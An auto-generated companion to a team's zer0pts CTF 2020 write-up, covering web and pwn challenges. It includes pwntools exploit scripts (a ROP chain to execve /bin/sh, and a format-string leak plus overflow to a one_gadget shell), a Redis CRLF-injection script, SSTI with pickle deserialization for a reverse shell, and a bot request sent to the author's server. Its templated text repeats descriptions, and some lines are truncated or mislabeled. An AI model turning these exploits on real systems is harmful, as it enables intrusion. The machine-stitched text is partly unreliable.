# zer0pts CTF 2020

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1B23838BEB231AEB`
> Repository: balsn/ctf_writeup
> Original path: 20200307-zer0ptsctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200307-zer0ptsctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** 20200307 Zer 0 Ptsctf
**Difficulty:** 

## Description

There is a SSTI vulnerability in page_not_found() function. We can append {{config}} to a valid Referer header to leak the server secret_key: Now we can forge a fake cookie to trigger the pickle.loads(our_forged_data) in load() function. We can get a reverse shell using the python pickle deserialization vulnerability. I use this to create fake cookie. Flag: <REDACTED_FLAG>

## Concept

There is a SSTI vulnerability in page_not_found() function. We can append {{config}} to a valid Referer header to leak the server secret_key: Now we can forge a fake cookie to trigger the pickle.loads(our_forged_data) in load() function. We can get a reverse shell using the python pickle deserialization vulnerability. I use this to create fake cookie. Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for zer0pts CTF 2020 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- notepad
- urlapp
- Can you guess it?
- MusicBlog

## Tools

python, pwntools, file

## Phases

### analysis: notepad

There is a SSTI vulnerability in page_not_found() function. We can append {{config}} to a valid Referer header to leak the server secret_key: Now we can forge a fake cookie to trigger the pickle.loads(our_forged_data) in load() function. We can get a reverse shell using the python pickle deserialization vulnerability. I use this to create fake cookie. Flag: <REDACTED_FLAG>

**Expected:** SECRET_KEY': b'Sh\xe3e R\x95\xdb\xb19\xf9\x18\xc3\xf6\xeco'

### analysis: urlapp

This challenge's flag is already included in the Redis server with KEY flag. The service will store the requested url into the Redis server with a random 16-hexbytes KEY. For instance, if we requested https://example.com to the service, it will first create a random 16-hexbytes KEY, says faceb00cdeadbeef, then execute the following Redis command SET faceb00cdeadbeef https://example.com. Now if you request https://[challenge]?q=faceb00cdeadbeef, it will execute GET faceb00cdeadbeef Redis command

```python
import requests

url = 'http://{target_ip}:8004/'

query = {'url': 'http://[URL]/?q=\r\n'}
r = requests.post(url, data=query)
code = r.content[-16:]
print code

p1 = "SCRIPT LOAD \"redis.call('APPEND', KEYS[2], redis.call('GET', KEYS[1])); return 1;\"\r\n"
p2 = "EVALSHA 7614be2a5fac38857cd5a98f26d710f988d1b25f 2 flag {}\r\n".format(code)
query = {'url': 'http://[URL]/?q=\r\n' + p1 + p2}
r = requests.post(url, data=query)

r = requests.get(url + '?q={}'.format(code))
```

**Expected:** return value https://example.

### analysis: Can you guess it?

In this challenge, if we set the source parameter, it will read the content of basename($_SERVER['PHP_SELF']) And our target is the config.php file, but the regular expression is hard to bypass. So I try to investigate the basename() function from php-src then I found this bug: https://bugs.php.net/bug.php?id=62119 The final payload is: /index.php/config.php/喵 => <REDACTED_FLAG>

```php
if (preg_match('/config\.php\/*$/i', $_SERVER['PHP_SELF'])) {
  exit("I don't know what you are thinking, but I won't let you read it :)");
}

highlight_file(basename($_SERVER['PHP_SELF']));
```

### analysis: MusicBlog

This challenge allows us to add tag in the post content. And the bot (worker) will click the "like" button of our post if we set the checkbox. The flag is in the User-agent of the bot, so our target is to let the bot send a request to our server. And there is a strip_tags() function, so it is hard to inject other HTML tags. Although has on* events, we can't run any javascript because of the strict CSP. The goal is obviously to clickjack the bot, so I look into the strips_tags() function. Then I

Documented artifact:
GET / HTTP/1.1
Host: kaibro.tw:9487
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: <REDACTED_FLAG>
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Referer: http://challenge/post.php?id=c8e7da47-b470-48b7-91cc-8bce3fd45cc3
Accept-Encoding: gzip, deflate
Accept-Language: en-US

### analysis: hipwn

A very simple BOF, just create ROP to execute execve("/bin/sh\x00") syscall. Flag: <REDACTED_FLAG>

Documented artifact:
ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, stripped

    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)

### analysis: hipwn (command 2)

A very simple BOF, just create ROP to execute execve("/bin/sh\x00") syscall. Flag: <REDACTED_FLAG>

```c
#include 

int main(void) {
  char name[0x100];
  puts("What's your team name?");
  gets(name);
  printf("Hi, %s. Welcome to zer0pts CTF 2020!\n", name);
  return 0;
}
```

### analysis: hipwn (command 3)

A very simple BOF, just create ROP to execute execve("/bin/sh\x00") syscall. Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python

import sys
from pwn import *

if len(sys.argv) == 1:
    r = process('./chall')
else:
    r = remote('{target_ip}', 9010)

buf = 0x604300
pop_rax = 0x400121
pop_rdi = 0x40141c
pop_rsi_r15 = 0x40141a
pop_rdx = 0x4023f5
syscall = 0x4024dd

payload = 'A'*248 + '/bin/sh\x00' + p64(buf)
payload += p64(pop_rax) + p64(0x3b) + p64(pop_rdi) + p64(0x604360) + p64(pop_rsi_r15) + p64(0) + p64(0) + p64(pop_rdx) + p64(0) + p64(syscall)
r.sendlineafter('name?\n', payload)

r.interactive()
```

### analysis: protrude

The challenge allocate long type with only 4 bytes (should be 8 bytes), so potential BOF. One main challenge is to leak something without overwrite the canary. We can overwrite the index value i to skip overwritting canary value. Then we return to calc_sum() (0x400897) again. Now we have two total sum values: First: Second: If we subtract the sum of these values, we can get the value of stack. After leak the value of stack, we can perform ROP to leak libc address and get shell. Flag: zer0pts{0op

Documented artifact:
ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/l, for GNU/Linux 3.2.0, BuildID[sha1]=e42523ac585386d5660842caf3c06fa61dcee15e, not stripped

    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)

**Expected:** return to calc_sum() (0x400897) again.

### analysis: protrude (command 2)

The challenge allocate long type with only 4 bytes (should be 8 bytes), so potential BOF. One main challenge is to leak something without overwrite the canary. We can overwrite the index value i to skip overwritting canary value. Then we return to calc_sum() (0x400897) again. Now we have two total sum values: First: Second: If we subtract the sum of these values, we can get the value of stack. After leak the value of stack, we can perform ROP to leak libc address and get shell. Flag: zer0pts{0op

Documented artifact:
0x7fffffffe540: 0x0000000000000000      0x0000000000000000
0x7fffffffe550: 0x0000000000000000      0x0000000000000000
0x7fffffffe560: 0x0000000000000000      0x0000000000000000
0x7fffffffe570: 0x0000000000000000      0x0000000000000000
0x7fffffffe580: 0x0000000000000000      0x0000000000000000
0x7fffffffe590: 0x0000000000000000      0x0000000000000000
0x7fffffffe5a0: 0x0000000000000000      0x0000000000000000
0x7fffffffe5b0: 0x0000000000000016      0x0000000000000000
0x7fffffffe5c0: 0x00007fffffffe540      0x5396b2b7f423f400
0x7fffffffe5d0: 0x0000000000000000      0x0000000000000000
0x7fffffffe5e0: 0x00007fffffffe5f0      0x0000000000400897

**Expected:** return to calc_sum() (0x400897) again.

### analysis: protrude (command 3)

The challenge allocate long type with only 4 bytes (should be 8 bytes), so potential BOF. One main challenge is to leak something without overwrite the canary. We can overwrite the index value i to skip overwritting canary value. Then we return to calc_sum() (0x400897) again. Now we have two total sum values: First: Second: If we subtract the sum of these values, we can get the value of stack. After leak the value of stack, we can perform ROP to leak libc address and get shell. Flag: zer0pts{0op

Documented artifact:
0x7fffffffe580: 0x0000000000000000      0x0000000000000000
0x7fffffffe590: 0x0000000000000000      0x0000000000000000
0x7fffffffe5a0: 0x0000000000000000      0x0000000000000000
0x7fffffffe5b0: 0x0000000000000000      0x0000000000000000
0x7fffffffe5c0: 0x0000000000000016      0x0000000000000000
0x7fffffffe5d0: 0x00007fffffffe580      0x5396b2b7f423f400
0x7fffffffe5e0: 0x0000000000000000      0x0000000000000000
0x7fffffffe5f0: 0x0000000000000000      0x0000000000400897
0x7fffffffe600: 0x0000000000000000      0x0000000000000000
0x7fffffffe610: 0x0000000000000000      0x0000000000000000
0x7fffffffe620: 0x0000000000000000      0x0000000000000000

**Expected:** return to calc_sum() (0x400897) again.

### analysis: grimoire

Format string vulnerability in error(), use this to leak canary, libc, heap, stack, ... grimoire_edit() can be used to overwrite filepath. Open /dev/stdin and read 65535 bytes to trigger BOF. Overwrite ret address to one_gadget and get shell. Flag: <REDACTED_FLAG>

Documented artifact:
ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/l, for GNU/Linux 3.2.0, BuildID[sha1]=b25a8b9761a63b64746b00cc2eaf2d670f730495, not stripped

    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled

### analysis: grimoire (command 2)

Format string vulnerability in error(), use this to leak canary, libc, heap, stack, ... grimoire_edit() can be used to overwrite filepath. Open /dev/stdin and read 65535 bytes to trigger BOF. Overwrite ret address to one_gadget and get shell. Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python

import sys
from pwn import *

if len(sys.argv) == 1:
    r = process('./chall')
else:
    r = remote('{target_ip}', 9008)

def openbook():
    r.sendlineafter('> ', '1')

def readbook():
    r.sendlineafter('> ', '2')

def editbook(offset, data, nl=1):
    r.sendlineafter('> ', '3')
    r.sendlineafter('Offset: ', str(offset))
    if nl == 1:
        r.sendlineafter('Text: ', data)
    else:
        r.sendafter('Text: ', data)
        sleep(0.1)

def closebook():
    r.sendlineafter('> ', '4')

openbook()
readbook()
editbook(0, 'a'*0x200, nl=0)
readbook()
r.recvuntil('a'*0x200)
heap = u64(r.recvuntil('*', drop=True).ljust(8, '\x00'))
log.success('heap: ' + hex(heap))

editbook(0x200, p64(0) + p64(1) + p64(0)*2 + '%10$p\x00', nl=0)
openbook()
canary = int(r.recvuntil(':', drop=True), 16)
log.success('canary: ' + hex(canary))

editbook(0x200, p64(0) + p64(1) + p64(0)*2 + '%11$p\x00', nl=0)
openbook()
stack = int(r.recvuntil(':', drop=True), 16)
log.success('stack: ' + hex(stack))

editbook(0x200, p64(0) + p64(1) + p64(0)*2 + '%14$p\x00', nl=0)
openbook()
code = int(r.recvuntil(':', drop=True), 16) - 0x1045
log.success('code: ' + hex(code))

editbook(0x200, p64(0) + p64(1) + p64(0)*2 + '%22$p\x00', nl=0)
openbook()
libc = int(r.recvuntil(':', drop=True), 16) - 0x21b97
log.success('libc: ' + hex(libc))
one_gadget = libc + 0x4f322

editbook(0x200, p64(0) + p64(0) + p64(0)*2 + '/dev/stdin\x00', nl=0)
openbook()
readbook()
payload = p64(canary)*66 + p64(0) + p64(one_gadget)
payload = payload.ljust(65535, '\x00')
r.sendline(payload)
r.interactive()
```

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20200307-zer0ptsctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20200307-zer0ptsctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
